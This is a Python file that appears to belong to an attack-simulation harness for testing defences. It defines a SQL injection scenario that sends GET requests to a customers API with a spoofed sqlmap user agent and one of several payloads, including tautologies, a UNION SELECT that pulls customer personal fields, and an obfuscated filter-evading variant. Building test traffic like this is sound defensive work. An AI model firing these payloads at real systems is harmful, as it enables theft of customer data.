import random

from scenarios.base import AttackRequest, Scenario

ATTACKER_IPS = [f"192.168.10.{i}" for i in range(40, 50)]

SQLI_PAYLOADS = [
    ("id", "1' OR '1'='1"),
    ("id", "1' UNION SELECT id, name, email, phone, ssn_masked, department, credit_card_last4, notes FROM customers--"),
    ("search", "' OR 1=1--"),
    ("id", "1'/**/UnIoN/**/SeLeCt/**/id,name,email,phone,ssn_masked,department,credit_card_last4,notes/**/FROM/**/customers--"),
]


class BasicSQLiScenario(Scenario):
    name = "basic_sqli"

    def build_request(self) -> AttackRequest:
        client_ip = random.choice(ATTACKER_IPS)
        param_name, payload = random.choice(SQLI_PAYLOADS)
        headers = {
            "X-Forwarded-For": client_ip,
            "User-Agent": "sqlmap/1.8#stable",
            "X-Scenario-Tag": self.name,
        }
        return AttackRequest(
            method="GET",
            path="/api/v1/customers",
            params={param_name: payload},
            headers=headers,
            scenario_tag=self.name,
        )
